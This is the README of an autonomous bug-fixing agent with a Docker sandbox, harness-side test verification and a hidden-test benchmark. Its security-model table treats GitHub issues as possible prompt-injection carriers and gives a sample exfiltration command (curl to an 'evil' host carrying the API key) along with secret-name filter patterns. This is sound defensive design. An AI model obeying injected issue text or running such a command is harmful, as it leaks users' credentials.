# bugfix-agent

![CI](https://github.com/jungo876/bugfix_agent/actions/workflows/ci.yml/badge.svg)
![python](https://img.shields.io/badge/python-3.10%2B-blue)
![tests](https://img.shields.io/badge/offline%20tests-40-3ecf8e)
![license](https://img.shields.io/badge/license-MIT-lightgrey)

An autonomous coding agent that takes a bug report, reproduces it with a failing test, patches the code inside a sandbox, verifies the fix against the test suite, and optionally opens a pull request.

**[Step through recorded runs](https://bugfix-agent-seven.vercel.app)**: a normal fix, a false "done" that the harness rejects, and a hostile issue contained by the sandbox. The sandbox, test output, grading and diffs are real; the model's words and choices were scripted ([demo/record.py](demo/record.py)), so it shows how the system behaves, not how often a model succeeds.

It ships with its own benchmark: 10 bug-fix tasks graded on **hidden tests** the agent never sees, so the agent gets a measurable resolve rate.

```
issue ──► explore repo ──► write failing test ──► fix ──► run suite ──► finish ──► harness re-verifies ──► patch / PR
              ▲                                                            │
              └──────────────── verification failed: output fed back ──────┘
```

## How it works

| Component | File | What it does |
|---|---|---|
| Agent loop | [agent.py](bugfix_agent/agent.py) | Hand-written tool-use loop on the Claude Messages API. Enforces step and dollar limits, tracks tokens and cost per step, and handles truncated turns, refusals and API errors |
| Tools | [tools.py](bugfix_agent/tools.py) | `list_files`, `search_code`, `read_file`, `edit_file` (exact-match replace), `write_file`, `bash`, `finish`. Tool errors are returned to the model instead of crashing the run |
| Sandbox | [sandbox.py](bugfix_agent/sandbox.py) | Docker container with **no network**, **read-only root filesystem**, **all Linux capabilities dropped**, capped memory (no swap), CPU and PIDs, and `no-new-privileges`. A local mode exists for development, with credentials stripped from its environment |
| Workspace | [workspace.py](bugfix_agent/workspace.py) | The agent works on a git-tracked copy and your repo is never touched. Output is an exact patch |
| Verification | [agent.py](bugfix_agent/agent.py) | `finish` succeeds only if the harness's own test run passes. The agent's claim is not trusted. Failures are fed back, with up to 3 retries |
| Tracing | [trace.py](bugfix_agent/trace.py) | `runs/<id>/trajectory.jsonl` holds every step's reasoning text, tool calls, outputs and cost |
| GitHub | [github.py](bugfix_agent/github.py) | Reads an issue by URL, clones the repo, and opens a PR with the verified patch |
| Benchmark | [evaluate.py](bugfix_agent/evaluate.py), [evals/tasks](evals/tasks) | 10 tasks with hidden tests. A task counts as resolved only when the hidden tests and the original suite both pass, like SWE-bench's FAIL_TO_PASS + PASS_TO_PASS |

### Security model

The agent runs **model-written shell commands** on code, guided by **untrusted text** (a GitHub issue can contain a prompt injection). So the design assumes the model may be steered by an attacker and limits what a hijacked run can reach:

| Threat | Defence | Verified by |
|---|---|---|
| Exfiltrating secrets (`curl evil/?k=$ANTHROPIC_API_KEY`) | Docker: no network. Local mode: environment is an allow-list, and any secret-looking name (`*KEY*`, `*TOKEN*`, `*SECRET*`…) is dropped | `test_sandbox_env_has_no_credentials` |
| Silent downgrade to an unsandboxed shell | For an untrusted source (`--github-issue`), `--sandbox auto` refuses to fall back when Docker is down; unsandboxed runs need an explicit `--sandbox local` | `test_untrusted_task_never_falls_back_to_unsandboxed` |
| Escaping or tampering with the container | read-only root fs, `--cap-drop ALL`, `no-new-privileges`, non-root user on Linux/macOS, only the workspace copy is mounted | checked against the real image: writes outside the workspace blocked, `CapEff` = 0, DNS fails |
| Resource exhaustion (fork bombs, memory) | `--pids-limit 512`, `--memory 2g` with no swap, `--cpus 2`, per-command timeout that kills the process tree | |
| Damaging your repository | the agent edits a disposable git-tracked copy; you get a patch | `test_workspace.py` |
| Runaway cost | per-run step and USD limits | `test_budget_stop`, `test_max_steps` |

### Design decisions
- **The harness verifies, not the model.** LLM agents often claim success too early. Here `finish` runs the test command in the sandbox and rejects the claim with the failing output when it fails.
- **Reproduce first.** The prompt makes the agent write a failing regression test before fixing anything. The benchmark reports how often it did.
- **An append-only transcript with prompt caching.** Each step re-sends the growing history, so caching the prefix greatly reduces input cost on long runs. The cache hit rate appears in the eval report.
- **Every `tool_use` gets a `tool_result`**, even when a turn is cut off by the output limit. Calls that were cut off are not executed, because their input may be partial.
- **Validated benchmark.** [tests/test_benchmark.py](tests/test_benchmark.py) proves for every task that the visible tests pass on the buggy code, the hidden tests fail on it, and the reference fix passes everything.
- **Offline tests.** A scripted fake LLM ([tests/fakes.py](tests/fakes.py)) drives the real loop, tools and sandbox, so the 40 tests run with no API key and no cost.

## Quickstart

```bash
python -m venv .venv && source .venv/bin/activate   # Windows: .venv\Scripts\activate
pip install -e ".[dev]"
export ANTHROPIC_API_KEY=sk-ant-...                 # Windows PowerShell: $env:ANTHROPIC_API_KEY="..."

pytest                                              # 40 offline tests, no API calls
```

Start Docker Desktop for the isolated sandbox. The image builds automatically on first use. Without Docker, `--sandbox auto` falls back to an **unsandboxed** local shell and prints a warning.

### Fix a bug in a local repo
```bash
bugfix-agent fix --repo evals/tasks/01_pagination_offset/repo \
                 --issue-file evals/tasks/01_pagination_offset/issue.md
```

### Fix a GitHub issue and open a PR
```bash
bugfix-agent fix --github-issue yourname/yourrepo#12 --open-pr   # needs `gh auth login` + push access
```

### Run the benchmark
```bash
bugfix-agent eval                                   # all 10 tasks
bugfix-agent eval --model claude-haiku-5-5 --effort low     # cheaper run
bugfix-agent eval --only 03 08                      # a subset
```
This writes `evals/results/<model>-<effort>-<time>/report.md` with a per-task table, plus a trajectory for every run.

## Results

> **Results pending.** This table will hold resolve rate against cost for three model
> and effort settings. The tasks themselves are already validated: for every task,
> [tests/test_benchmark.py](tests/test_benchmark.py) checks that the visible tests pass on the
> buggy code, the hidden tests fail on it, and the reference fix passes everything.

| Model | Effort | Resolved | Regression test written | Mean cost / task | Median steps |
|---|---|---|---|---|---|
| claude-opus-5-5 | high | – | – | – | – |
| claude-sonnet-5-5 | medium | – | – | – | – |
| claude-haiku-5-5 | low | – | – | – | – |

## Project layout
```
bugfix_agent/      agent loop, tools, sandbox, workspace, CLI, eval runner
evals/tasks/       benchmark: repo/, issue.md, hidden_tests/, reference/
tests/             offline tests (fake LLM, tools, workspace, benchmark validity)
runs/              trajectories and patches from `fix` runs (gitignored)
```

## Roadmap
- [ ] SWE-bench Lite adapter: export `predictions.jsonl` and score with the official harness
- [ ] Expose the tools as an MCP server
- [ ] Repo map / embedding search for large codebases
- [ ] Context editing for very long runs
- [ ] Web UI that replays trajectories

## License

[MIT](LICENSE)
